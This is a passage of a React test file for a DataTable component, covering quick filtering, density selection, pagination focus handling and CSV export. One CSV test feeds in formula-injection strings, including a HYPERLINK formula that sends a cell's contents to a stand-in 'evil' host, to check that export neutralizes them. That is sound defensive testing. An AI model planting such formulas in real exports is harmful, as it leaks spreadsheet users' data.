      expect(screen.getByRole('searchbox', { name: 'Search…' })).toBeInTheDocument();
    });

    it('filters rows by a case-insensitive substring match against any column, resetting the page to 1', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter rowKey={r => r.id} />);

      // Navigate to page 3 first, to prove filtering resets it.
      fireEvent.click(screen.getByLabelText('Next page'));
      fireEvent.click(screen.getByLabelText('Next page'));
      expect(screen.getByText('3 / 5')).toBeInTheDocument();

      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'item 42' } });
      expect(screen.getByText('Item 42')).toBeInTheDocument();
      expect(screen.queryByText('Item 1')).not.toBeInTheDocument();
      expect(screen.queryByText('Item 41')).not.toBeInTheDocument();
      // Exactly one match -- pagination reflects a single-row result set,
      // and the page reset back to 1 rather than staying clamped wherever
      // usePagination's own automatic clamping would have landed it.
      expect(screen.getByText('Showing 1 to 1 of 1 entries')).toBeInTheDocument();
      expect(screen.getByText('1 / 1')).toBeInTheDocument();
    });

    it('matches an accessorFn column by its computed value, not a direct property read', () => {
      interface ScoredItem {
        id: number;
        first: string;
        last: string;
      }
      const people: ScoredItem[] = [
        { id: 1, first: 'Charlie', last: 'Zulu' },
        { id: 2, first: 'Alice', last: 'Yankee' },
        { id: 3, first: 'Bob', last: 'Xray' },
      ];
      const nameColumns: Column<ScoredItem>[] = [{ key: 'fullName', title: 'Full Name', accessorFn: r => `${r.first} ${r.last}` }];

      render(<DataTable data={people} columns={nameColumns} defaultPageSize={10} quickFilter />);
      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'yankee' } });
      expect(screen.getByText('Alice Yankee')).toBeInTheDocument();
      expect(screen.queryByText('Charlie Zulu')).not.toBeInTheDocument();
    });

    // Issue #372: quickFilterFields scopes which columns quickFilter
    // searches against, defaulting to every column when omitted.
    it('quickFilterFields restricts matching to only the named columns', () => {
      interface Contact {
        id: number;
        name: string;
        email: string;
      }
      const contacts: Contact[] = [
        { id: 1, name: 'Alice', email: 'alice@example.com' },
        { id: 2, name: 'Bob', email: 'zulu@example.com' },
      ];
      const contactColumns: Column<Contact>[] = [
        { key: 'name', title: 'Name' },
        { key: 'email', title: 'Email' },
      ];

      render(
        <DataTable data={contacts} columns={contactColumns} defaultPageSize={10} quickFilter quickFilterFields={['name']} />
      );
      // "zulu" only appears in Bob's email, not his name -- with the search
      // scoped to just `name`, it should match nothing.
      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'zulu' } });
      expect(screen.queryByText('Bob')).not.toBeInTheDocument();

      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'bob' } });
      expect(screen.getByText('Bob')).toBeInTheDocument();
    });

    it('quickFilterFields also scopes the matchCount reported on datatable:filtered', () => {
      interface Contact {
        id: number;
        name: string;
        email: string;
      }
      const contacts: Contact[] = [
        { id: 1, name: 'Alice', email: 'alice@example.com' },
        { id: 2, name: 'Bob', email: 'zulu@example.com' },
      ];
      const contactColumns: Column<Contact>[] = [
        { key: 'name', title: 'Name' },
        { key: 'email', title: 'Email' },
      ];
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:filtered', handler);

      render(
        <DataTable
          id="scoped-filter-table"
          data={contacts}
          columns={contactColumns}
          defaultPageSize={10}
          quickFilter
          quickFilterFields={['name']}
        />
      );
      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'zulu' } });
      expect(handler).toHaveBeenLastCalledWith({ id: 'scoped-filter-table', value: 'zulu', matchCount: 0 });
      unsub();
    });

    // Regression for a real, Gemini-caught defect: a consumer passing
    // quickFilterFields as an inline array literal (an entirely normal way
    // to pass this prop, e.g. `quickFilterFields={['name', 'email']}`)
    // gets a NEW array reference every render. Without stabilizing the
    // internal memo's own dependency (see useTableQuickFilter.ts's own
    // comment -- serializes to a joined string, the same technique
    // DataTable.tsx's own resetKey already uses for sortBy), that new
    // reference would recompute filteredData on every single render
    // regardless of whether the actual field list changed at all,
    // defeating the whole point of memoizing it.
    it("filteredData stays referentially stable across a rerender that passes a new (but equal-content) quickFilterFields array", () => {
      interface Contact {
        id: number;
        name: string;
        email: string;
      }
      const contacts: Contact[] = [{ id: 1, name: 'Alice', email: 'alice@example.com' }];
      const contactColumns: Column<Contact>[] = [
        { key: 'name', title: 'Name' },
        { key: 'email', title: 'Email' },
      ];

      const { result, rerender } = renderHook(
        ({ quickFilterFields }) =>
          useTableQuickFilter({
            data: contacts,
            columns: contactColumns,
            tableId: 'stability-test',
            quickFilterValue: 'alice',
            quickFilterFields,
          }),
        { initialProps: { quickFilterFields: ['name'] } }
      );
      const firstFilteredData = result.current.filteredData;

      // A brand-new array literal with the SAME content -- exactly what a
      // consumer writing `quickFilterFields={['name']}` inline produces on
      // every one of their own renders.
      rerender({ quickFilterFields: ['name'] });
      expect(result.current.filteredData).toBe(firstFilteredData);
    });

    it('clearing the filter shows every row again', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter />);
      const input = screen.getByRole('searchbox');
      fireEvent.change(input, { target: { value: 'item 42' } });
      expect(screen.queryByText('Item 1')).not.toBeInTheDocument();

      fireEvent.change(input, { target: { value: '' } });
      expect(screen.getByText('Item 1')).toBeInTheDocument();
      expect(screen.getByText('Showing 1 to 10 of 50 entries')).toBeInTheDocument();
    });

    it('supports a controlled quickFilterValue, calling onQuickFilterChange instead of managing its own state', () => {
      const onQuickFilterChange = vi.fn();
      const { rerender } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter quickFilterValue="" onQuickFilterChange={onQuickFilterChange} />
      );
      const input = screen.getByRole('searchbox') as HTMLInputElement;
      fireEvent.change(input, { target: { value: 'item 42' } });
      expect(onQuickFilterChange).toHaveBeenLastCalledWith('item 42');
      // Still unfiltered -- the parent hasn't re-rendered with the new value yet.
      expect(input.value).toBe('');
      expect(screen.getByText('Item 1')).toBeInTheDocument();

      rerender(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter quickFilterValue="item 42" onQuickFilterChange={onQuickFilterChange} />
      );
      expect(screen.getByText('Item 42')).toBeInTheDocument();
      expect(screen.queryByText('Item 1')).not.toBeInTheDocument();
    });

    it('emits datatable:filtered with the value and the resulting match count', () => {
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:filtered', handler);
      render(<DataTable id="filter-table" data={testData} columns={testColumns} defaultPageSize={10} quickFilter />);
      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'item 42' } });
      expect(handler).toHaveBeenLastCalledWith({ id: 'filter-table', value: 'item 42', matchCount: 1 });
      unsub();
    });

    it('aria-rowcount reflects the filtered count, not the full unfiltered dataset', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} quickFilter />);
      expect(container.querySelector('table')).toHaveAttribute('aria-rowcount', '51'); // 50 rows + header
      fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'item 42' } });
      expect(container.querySelector('table')).toHaveAttribute('aria-rowcount', '2'); // 1 row + header
    });
  });

  describe('density selector + itemHeight/density disconnect fix (issue #339)', () => {
    it('defaults the real row height to normal density (44px) when itemHeight is omitted', () => {
      render(<DataTable data={testData} columns={testColumns} pagination={false} containerHeight={200} rowKey={r => r.id} />);
      const row = screen.getByText('Item 1').closest('tr')!;
      expect(row).toHaveStyle({ height: '44px' });
    });

    // Density is a ladder step now (#1208): old compact = sm. Its row height is
    // 8 * (2.5 + 3 * 0.75) = 38px (md = 44px, the old normal).
    it('derives the real row height from overrides.density (sm = 38px) when itemHeight is omitted', () => {
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          rowKey={r => r.id}
          overrides={{ density: setTo({ step: 'sm' }) }}
        />
      );
      const row = screen.getByText('Item 1').closest('tr')!;
      expect(row).toHaveStyle({ height: '38px' });
    });

    it('an explicit itemHeight prop always wins over the density-derived default', () => {
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          rowKey={r => r.id}
          overrides={{ density: setTo({ step: 'sm' }) }}
          itemHeight={100}
        />
      );
      const row = screen.getByText('Item 1').closest('tr')!;
      expect(row).toHaveStyle({ height: '100px' });
    });

    it('renders no density toggle group by default', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(screen.queryByRole('radiogroup', { name: 'Row density' })).not.toBeInTheDocument();
    });

    it('renders a labeled compact/normal/spacious radio group when densitySelector is true', () => {
      // Composes <ToggleGroup> (see DataTable.tsx's own comment right
      // where it's rendered) rather than 3 hand-rolled Buttons -- a
      // single-select ToggleGroup renders the real WAI-ARIA "Radio
      // Group" pattern (role="radiogroup" on the root, role="radio" +
      // aria-checked on each option), not role="button" +
      // aria-pressed. The group's own aria-label ("Row density") now
      // carries that context at the group level, the same way a native
      // <fieldset><legend> does -- each option's own accessible name is
      // just its plain label, no per-item prefix needed anymore.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector />);
      const group = screen.getByRole('radiogroup', { name: 'Row density' });
      expect(within(group).getByRole('radio', { name: 'Compact' })).toBeInTheDocument();
      expect(within(group).getByRole('radio', { name: 'Normal' })).toBeInTheDocument();
      expect(within(group).getByRole('radio', { name: 'Spacious' })).toBeInTheDocument();
    });

    it('issue #591: the density options, Export CSV, and Columns are icon-only (real lucide-react SVGs), with their pre-existing accessible names untouched', () => {
      // ToggleGroupOption has no separate aria-label per option (its
      // accessible name IS whatever's in `label`, by design), so the real
      // accessible string moves into a <VisuallyHidden> label rather than
      // disappearing. Export CSV/Columns are plain Buttons, so aria-label
      // alone is enough to short-circuit accessible-name computation
      // regardless of icon content.
      //
      // No WCAG SC 2.5.3 (Label in Name) concern here, unlike the
      // discarded S/M/L-letter version from an earlier iteration of this
      // issue (Gemini, PR #592): a purely pictographic SVG icon carries no
      // visible TEXT for the accessible name to have to contain. Every
      // lucide-react icon also defaults to aria-hidden="true" on its own
      // <svg> automatically (confirmed in lucide-react's source), so
      // nothing extra needs to be added at each call site for that either.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector csvExport columnVisibility />);

      const compactRadio = screen.getByRole('radio', { name: 'Compact' });
      expect(compactRadio.querySelector('svg')).toHaveAttribute('aria-hidden', 'true');
      expect(compactRadio.querySelector('svg')).toHaveClass('lucide-rows-4');

      const exportButton = screen.getByRole('button', { name: 'Export CSV' });
      expect(exportButton).not.toHaveTextContent('Export CSV');
      expect(exportButton).toHaveAttribute('title', 'Export CSV');

      const columnsButton = screen.getByRole('button', { name: 'Columns' });
      expect(columnsButton).not.toHaveTextContent('Columns');
      expect(columnsButton).toHaveAttribute('title', 'Columns');
    });

    it('clicking a density option updates the real row height live, uncontrolled', () => {
      render(<DataTable data={testData} columns={testColumns} pagination={false} containerHeight={200} rowKey={r => r.id} densitySelector />);
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '44px' });

      fireEvent.click(screen.getByRole('radio', { name: 'Spacious' }));
      // lg: 8 * (2.5 + 3 * 1.5) = 56px.
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '56px' });
      expect(screen.getByRole('radio', { name: 'Spacious' })).toHaveAttribute('aria-checked', 'true');
      expect(screen.getByRole('radio', { name: 'Normal' })).toHaveAttribute('aria-checked', 'false');
    });

    // Regression: composing <ToggleGroup> (a real role="radiogroup") for
    // density means clicking the ALREADY-selected option used to call
    // the primitive's own onItemDeactivate, setting density to '' -- an invalid
    // TableDensity that made DENSITY_ROW_HEIGHT_PX[''] resolve to
    // `undefined`, itemHeight become `undefined`, and (with
    // defaultPageSize="auto") an eventual NaN pageSize crash the whole
    // component with "Too many re-renders" -- a real, confirmed crash in a
    // live browser, not a theoretical edge case. Fixed at the source
    // (ToggleGroup.tsx's own handleValueChange ignores an empty-string
    // deselect in type="single" mode), verified here at the actual
    // consumption site so a future regression can't silently reintroduce
    // the crash.
    it('re-clicking the already-selected density option is a no-op, not a crash (regression)', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize="auto" densitySelector />);

      expect(() => fireEvent.click(screen.getByRole('radio', { name: 'Normal' }))).not.toThrow();
      expect(screen.getByRole('radio', { name: 'Normal' })).toHaveAttribute('aria-checked', 'true');
      // The table itself is still there, still rendering real rows -- not
      // an unmounted/crashed tree.
      expect(screen.getByRole('grid')).toBeInTheDocument();
    });

    it('supports a controlled density, calling onDensityChange instead of managing its own state', () => {
      const onDensityChange = vi.fn();
      const { rerender } = render(
        <DataTable
          data={testData}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          rowKey={r => r.id}
          densitySelector
          density="md"
          onDensityChange={onDensityChange}
        />
      );
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));
      expect(onDensityChange).toHaveBeenLastCalledWith('sm');
      // Still normal -- the parent hasn't re-rendered with the new value yet.
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '44px' });

      rerender(
        <DataTable
          data={testData}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          rowKey={r => r.id}
          densitySelector
          density="sm"
          onDensityChange={onDensityChange}
        />
      );
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '38px' });
    });

    it('a live density change takes precedence over overrides.density once the feature is engaged', () => {
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          rowKey={r => r.id}
          overrides={{ density: setTo({ step: 'lg' }) }}
          densitySelector
        />
      );
      // Seeded from overrides.density since no density/defaultDensity was given.
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '56px' });
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));
      expect(screen.getByText('Item 1').closest('tr')).toHaveStyle({ height: '38px' });
    });

    it('emits datatable:density_changed with this table\'s id and the new density', () => {
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:density_changed', handler);
      render(<DataTable id="density-table" data={testData} columns={testColumns} defaultPageSize={10} densitySelector />);
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));
      expect(handler).toHaveBeenLastCalledWith({ id: 'density-table', density: 'sm' });
      unsub();
    });
  });

  // Regression coverage for issue #499: a density change used to snap
  // row height/padding instantly. useDensityCrossFade (own file) clones
  // the OUTGOING table's real rendered DOM as a static, inert overlay
  // that fades out on top of the live table (which re-renders normally,
  // immediately, at the new density underneath) -- see that hook's own
  // comment for the full reasoning, including why this needs a JS-level
  // read of `--ai-duration-normal` rather than relying on
  // the CSS variable's own collapse-to-0s (the mechanism itself must be
  // skipped under reduced motion, not merely animate at 0 duration).
  //
  // jsdom has no real layout/CSS-transition engine (can't observe an
  // actual animated opacity value or a real `transitionend`, per this
  // repo's own established limitation -- see AGENTS.md's "CSS/real-
  // layout invisibility" entry), so these assert the one thing jsdom
  // *can* see: that a snapshot clone is actually inserted (with
  // `inert`/`aria-hidden`/stripped ids) when a real, non-zero duration
  // is in effect, and that a real `transitionend` removes it again. A
  // Playwright e2e test covers the actual visual fade
  // (e2e/datatable-density-crossfade.spec.ts).
  describe('regression coverage: density change cross-fades the row set instead of slamming (issue #499)', () => {
    // useDensityCrossFade defaults an UNRESOLVED --ai-duration-normal
    // to "reduced motion" (skip the clone mechanism entirely) specifically
    // so the many OTHER density tests above -- none of which mount a real
    // ThemeProvider, so the variable is never set -- don't spuriously
    // trigger it. Setting it directly on the rendered <table> (a real
    // inline style, not something that needs cascade/inheritance
    // resolution) is what actually activates it here.
    function setRealTransitionDuration(container: HTMLElement, value = '0.2s') {
      const table = container.querySelector('table')!;
      table.style.setProperty('--ai-duration-normal', value);
    }

    it('inserts an inert, aria-hidden snapshot clone of the outgoing table when density changes with a real transition duration in effect', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector overrides={{ density: setTo({ step: 'md' }) }} />
      );
      setRealTransitionDuration(container);

      expect(container.querySelectorAll('table').length).toBe(1);
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));

      const tables = container.querySelectorAll('table');
      expect(tables.length).toBe(2);
      const [liveTable, snapshot] = Array.from(tables);
      expect(snapshot.hasAttribute('inert')).toBe(true);
      expect(snapshot.getAttribute('aria-hidden')).toBe('true');
      expect(liveTable.hasAttribute('inert')).toBe(false);
    });

    it('strips every id from the snapshot clone so it can never collide with the live table\'s own ids', () => {
      const { container } = render(
        <DataTable id="density-id-table" data={testData} columns={testColumns} defaultPageSize={10} densitySelector overrides={{ density: setTo({ step: 'md' }) }} />
      );
      setRealTransitionDuration(container);
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));

      const tables = container.querySelectorAll('table');
      const snapshot = tables[1];
      expect(snapshot.querySelectorAll('[id]').length).toBe(0);
      expect(snapshot.id).toBe('');
    });

    it('removes the snapshot once a real transitionend fires for its own opacity', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector overrides={{ density: setTo({ step: 'md' }) }} />
      );
      setRealTransitionDuration(container);
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));

      expect(container.querySelectorAll('table').length).toBe(2);
      const snapshot = container.querySelectorAll('table')[1];
      fireEvent.transitionEnd(snapshot, { propertyName: 'opacity' });
      expect(container.querySelectorAll('table').length).toBe(1);
    });

    it('does not clone anything when --ai-duration-normal resolves to 0s (reduced motion)', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector overrides={{ density: setTo({ step: 'md' }) }} />
      );
      setRealTransitionDuration(container, '0s');
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));

      expect(container.querySelectorAll('table').length).toBe(1);
    });

    it('does not clone anything when no real transition duration is in effect (no ThemeProvider mounted) -- the established default for every other density test in this file', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} densitySelector overrides={{ density: setTo({ step: 'md' }) }} />
      );
      fireEvent.click(screen.getByRole('radio', { name: 'Compact' }));

      expect(container.querySelectorAll('table').length).toBe(1);
    });
  });

  // Regression coverage for issue #517 (the pagination half of #499's
  // own split): the row-set cross-fade generalizes to a page/pageSize
  // change via the same useRowSetCrossFade mechanism the density suite
  // above already exercises -- these tests focus on what's genuinely
  // NEW for this trigger: the clone activates on a page change too, and
  // the real, pre-existing (not introduced by this feature) focus-loss
  // gap on a data-derived rowKey now gets an explicit restoration.
  describe('regression coverage: pagination change cross-fades the row set, restoring focus when rowKey remounts it (issue #517)', () => {
    function setRealTransitionDuration(container: HTMLElement, value = '0.2s') {
      const table = container.querySelector('table')!;
      table.style.setProperty('--ai-duration-normal', value);
    }

    it('inserts an inert, aria-hidden snapshot clone of the outgoing page when the page changes', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      setRealTransitionDuration(container);

      expect(container.querySelectorAll('table').length).toBe(1);
      fireEvent.click(screen.getByRole('button', { name: 'Next page' }));

      const tables = container.querySelectorAll('table');
      expect(tables.length).toBe(2);
      expect(tables[1].hasAttribute('inert')).toBe(true);
      expect(tables[1].getAttribute('aria-hidden')).toBe('true');
    });

    // Real e2e discrepancy found while verifying this (documented at
    // length in useRowSetCrossFade's own comment): a REAL browser click
    // on ANY button moves real focus to that button as native default
    // behavior BEFORE React's click handler/re-render even runs -- so a
    // genuine click on DataTable's own Next-page button can never
    // reach this code path at all (by the time this hook's render-phase
    // check runs, focus has already, correctly, moved to the button --
    // matching the "does not steal focus" test below, not this one).
    // jsdom's `fireEvent.click` does NOT also move real focus, which is
    // exactly why it's the right tool HERE: it exercises the underlying
    // restore LOGIC using a representative "the page changed" trigger,
    // matching the REAL, reachable case this feature targets -- a
    // `page` prop changing from something other than a click inside
    // this table's own UI (a URL/history sync, a live collaborative
    // update, a timer-driven auto-advance).
    it('restores focus to the same grid position on the new page when a data-derived rowKey remounted the previously-focused row', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} />
      );

      // A real data cell -- col 1 is the first data column (no
      // selectable/rowCommands here, so col 0 is "ID"). Wrapped in
      // act() -- a raw .focus() call bypasses fireEvent's own
      // auto-wrapping, and the resulting onFocus handler (which syncs
      // useTableKeyboardNav's own focusedRow/focusedCol state to match)
      // needs to actually flush before this test's own assumptions
      // about that state hold (AGENTS.md's own "act() warnings are not
      // noise" case 4 -- a raw DOM .focus()/.blur()/.click() call).
      const cell = container.querySelector('[data-ai-grid-row="2"][data-ai-grid-col="0"]') as HTMLElement;
      act(() => {
        cell.focus();
      });
      expect(document.activeElement).toBe(cell);

      fireEvent.click(screen.getByRole('button', { name: 'Next page' }));

      // The OLD cell (still referenced) is gone from the live tree --
      // confirms this test actually exercises a real remount, not a
      // coincidental DOM-node reuse.
      expect(cell.isConnected).toBe(false);

      // Focus lands on the SAME grid coordinate in the NEW page's real
      // (non-cloned, non-inert) table.
      const restoredCell = container.querySelector('table:not([inert]) [data-ai-grid-row="2"][data-ai-grid-col="0"]');
      expect(document.activeElement).toBe(restoredCell);
    });

    it('does not steal focus onto the grid when the page change was triggered from outside it', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} />);

      const nextButton = screen.getByRole('button', { name: 'Next page' });
      nextButton.focus();
      expect(document.activeElement).toBe(nextButton);

      fireEvent.click(nextButton);

      // Focus stays right where the user actually put it -- restoreFocus
      // must never fire when the grid never had real focus to begin with.
      expect(document.activeElement).toBe(nextButton);
    });

    it('does not need to restore anything with the default index-based rowKey fallback -- the same row/col position survives automatically, matching density\'s own behavior', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

      const cell = container.querySelector('[data-ai-grid-row="2"][data-ai-grid-col="0"]') as HTMLElement;
      act(() => {
        cell.focus();
      });

      fireEvent.click(screen.getByRole('button', { name: 'Next page' }));

      // Same DOM node (index-based key, never remounted) -- still
      // connected and still focused, no restoration needed or triggered.
      expect(cell.isConnected).toBe(true);
      expect(document.activeElement).toBe(cell);
    });
  });

  describe('CSV export (issue #338)', () => {
    // Shared setup for every test that actually triggers a download --
    // jsdom implements neither URL.createObjectURL/revokeObjectURL nor real
    // <a> navigation, the same gap FileUpload/ThemeEditor/themeFileTransfer's
    // own existing tests already work around with this exact pattern (see
    // ThemeEditor.test.tsx's "Export theme downloads a .json snapshot" test).
    function mockDownload() {
      let capturedBlob: Blob | undefined;
      const createObjectURL = vi.fn((blob: Blob) => {
        capturedBlob = blob;
        return 'blob:mock-url';
      });
      const revokeObjectURL = vi.fn();
      const originalCreate = URL.createObjectURL;
      const originalRevoke = URL.revokeObjectURL;
      URL.createObjectURL = createObjectURL as any;
      URL.revokeObjectURL = revokeObjectURL as any;
      const clickSpy = vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
      const appendSpy = vi.spyOn(document.body, 'appendChild');
      return {
        getBlob: () => capturedBlob!,
        getAnchor: () =>
          appendSpy.mock.calls.map(([el]) => el).find((el): el is HTMLAnchorElement => el instanceof HTMLAnchorElement)!,
        revokeObjectURL,
        restore: () => {
          clickSpy.mockRestore();
          appendSpy.mockRestore();
          URL.createObjectURL = originalCreate;
          URL.revokeObjectURL = originalRevoke;
        },
      };
    }

    it('renders no export button by default', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(screen.queryByRole('button', { name: 'Export CSV' })).not.toBeInTheDocument();
    });

    it('renders an "Export CSV" button when csvExport is true', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} csvExport />);
      expect(screen.getByRole('button', { name: 'Export CSV' })).toBeInTheDocument();
    });

    it('clicking Export CSV downloads a file named export.csv by default', () => {
      const mock = mockDownload();
      try {
        render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} csvExport />);
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        expect(mock.getAnchor().download).toBe('export.csv');
        expect(mock.revokeObjectURL).toHaveBeenCalledWith('blob:mock-url');
      } finally {
        mock.restore();
      }
    });

    it('csvExportFileName overrides the default download file name', () => {
      const mock = mockDownload();
      try {
        render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} csvExport csvExportFileName="people.csv" />);
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        expect(mock.getAnchor().download).toBe('people.csv');
      } finally {
        mock.restore();
      }
    });

    it('exports the FULL filtered + sorted dataset, not just the current page, verified via the Blob text (async .text())', async () => {
      const mock = mockDownload();
      try {
        render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} csvExport />);
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        const text = await mock.getBlob().text();
        const lines = text.replace(/^\uFEFF/, '').split('\r\n');
        expect(lines[0]).toBe('ID,Name');
        expect(lines).toHaveLength(1 + testData.length); // header + all 50 rows, not just the 10-row page
        expect(lines[1]).toBe('1,Item 1');
        expect(lines[50]).toBe('50,Item 50');
      } finally {
        mock.restore();
      }
    });

    it('respects the current sort order in the exported rows', async () => {
      const mock = mockDownload();
      try {
        render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} csvExport sortBy={[{ key: 'id', direction: 'desc' }]} />);
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        const text = await mock.getBlob().text();
        const lines = text.replace(/^\uFEFF/, '').split('\r\n');
        expect(lines[1]).toBe('50,Item 50');
        expect(lines[2]).toBe('49,Item 49');
      } finally {
        mock.restore();
      }
    });

    it('emits datatable:exported with this table\'s id and the full row count', () => {
      const mock = mockDownload();
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:exported', handler);
      try {
        render(<DataTable id="export-table" data={testData} columns={testColumns} defaultPageSize={10} csvExport />);
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        expect(handler).toHaveBeenCalledWith({ id: 'export-table', rowCount: 50 });
      } finally {
        unsub();
        mock.restore();
      }
    });
  });

  describe('columnsToCsv (csvExport.ts internal, issue #338)', () => {
    interface Person {
      id: number;
      name: string;
      note: string | null;
    }
    const cols: Column<Person>[] = [
      { key: 'id', title: 'ID' },
      { key: 'name', title: 'Name' },
      { key: 'note', title: 'Note' },
    ];

    it('joins header + rows with \\r\\n, per RFC 4180', () => {
      const csv = columnsToCsv(cols, [{ id: 1, name: 'Ada', note: null }]);
      expect(csv).toBe('ID,Name,Note\r\n1,Ada,');
    });

    it('quotes a field containing a comma, doubling any embedded quote', () => {
      const csv = columnsToCsv(cols, [{ id: 1, name: 'Ada, "The First"', note: null }]);
      expect(csv).toBe('ID,Name,Note\r\n1,"Ada, ""The First""",');
    });

    it('quotes a field containing an embedded newline', () => {
      const csv = columnsToCsv(cols, [{ id: 1, name: 'Line1\nLine2', note: null }]);
      expect(csv).toBe('ID,Name,Note\r\n1,"Line1\nLine2",');
    });

    it('resolves a value via accessorFn when given, over a plain record[key] read', () => {
      const derivedCols: Column<Person>[] = [
        { key: 'id', title: 'ID' },
        { key: 'name', title: 'Upper Name', accessorFn: r => r.name.toUpperCase() },
      ];
      const csv = columnsToCsv(derivedCols, [{ id: 1, name: 'ada', note: null }]);
      expect(csv).toBe('ID,Upper Name\r\n1,ADA');
    });

    it('renders null/undefined as an empty field, not the literal string "null"/"undefined"', () => {
      const csv = columnsToCsv(cols, [{ id: 1, name: 'Ada', note: undefined as unknown as null }]);
      expect(csv).toBe('ID,Name,Note\r\n1,Ada,');
    });

    it('neutralizes text that a spreadsheet would run as a formula (#951)', () => {
      const rows = ['=1+1', '+cmd', '-2+3', '@SUM(A1)', '\tx', '=HYPERLINK("http://evil/?"&A1,"x")'].map((name, i) => ({ id: i, name, note: null }));
      const lines = columnsToCsv(cols, rows).split('\r\n').slice(1).map(l => l.split(',')[1]);
      expect(lines.slice(0, 5)).toEqual(["'=1+1", "'+cmd", "'-2+3", "'@SUM(A1)", "'\tx"]);
      // Neutralized first, then quoted as usual (it contains quotes and a comma).
      expect(columnsToCsv(cols, [rows[5]])).toBe('ID,Name,Note\r\n5,"\'=HYPERLINK(""http://evil/?""&A1,""x"")",');
    });

    it('leaves real numbers alone, including negatives, and neutralizes a formula-like header', () => {
      const numCols: Column<{ id: number; delta: number }>[] = [{ key: 'id', title: 'ID' }, { key: 'delta', title: '=Delta' }];
      expect(columnsToCsv(numCols, [{ id: 1, delta: -5 }])).toBe("ID,'=Delta\r\n1,-5");
    });
  });

  describe('column show/hide (issue #340)', () => {
    // Base UI's Menu opens on mousedown, not click (a plain fireEvent.click
    // on the trigger is a silent no-op, the menu just never opens).
    async function openColumnsMenu() {
      await actAndSettle(() => fireEvent.mouseDown(screen.getByRole('button', { name: 'Columns' })));
    }

    // The menu deliberately stays open across a CheckboxItem toggle (see
    // the component's own comment), so tests close it before moving on.
    async function closeColumnsMenu() {
      await actAndSettle(() => fireEvent.keyDown(document.activeElement ?? document.body, { key: 'Escape' }));
    }

    it('renders no Columns button by default', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(screen.queryByRole('button', { name: 'Columns' })).not.toBeInTheDocument();
    });

    it('renders a Columns button when columnVisibility is true, listing every column as a checked item', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility />);
      await openColumnsMenu();
      expect(screen.getByRole('menuitemcheckbox', { name: 'ID' })).toHaveAttribute('aria-checked', 'true');
      expect(screen.getByRole('menuitemcheckbox', { name: 'Name' })).toHaveAttribute('aria-checked', 'true');
    });

    it('unchecking a column removes its header and body cells, uncontrolled', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility rowKey={r => r.id} />);
      expect(screen.getByRole('columnheader', { name: 'Name' })).toBeInTheDocument();

      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
      await closeColumnsMenu();

      expect(screen.queryByRole('columnheader', { name: 'Name' })).not.toBeInTheDocument();
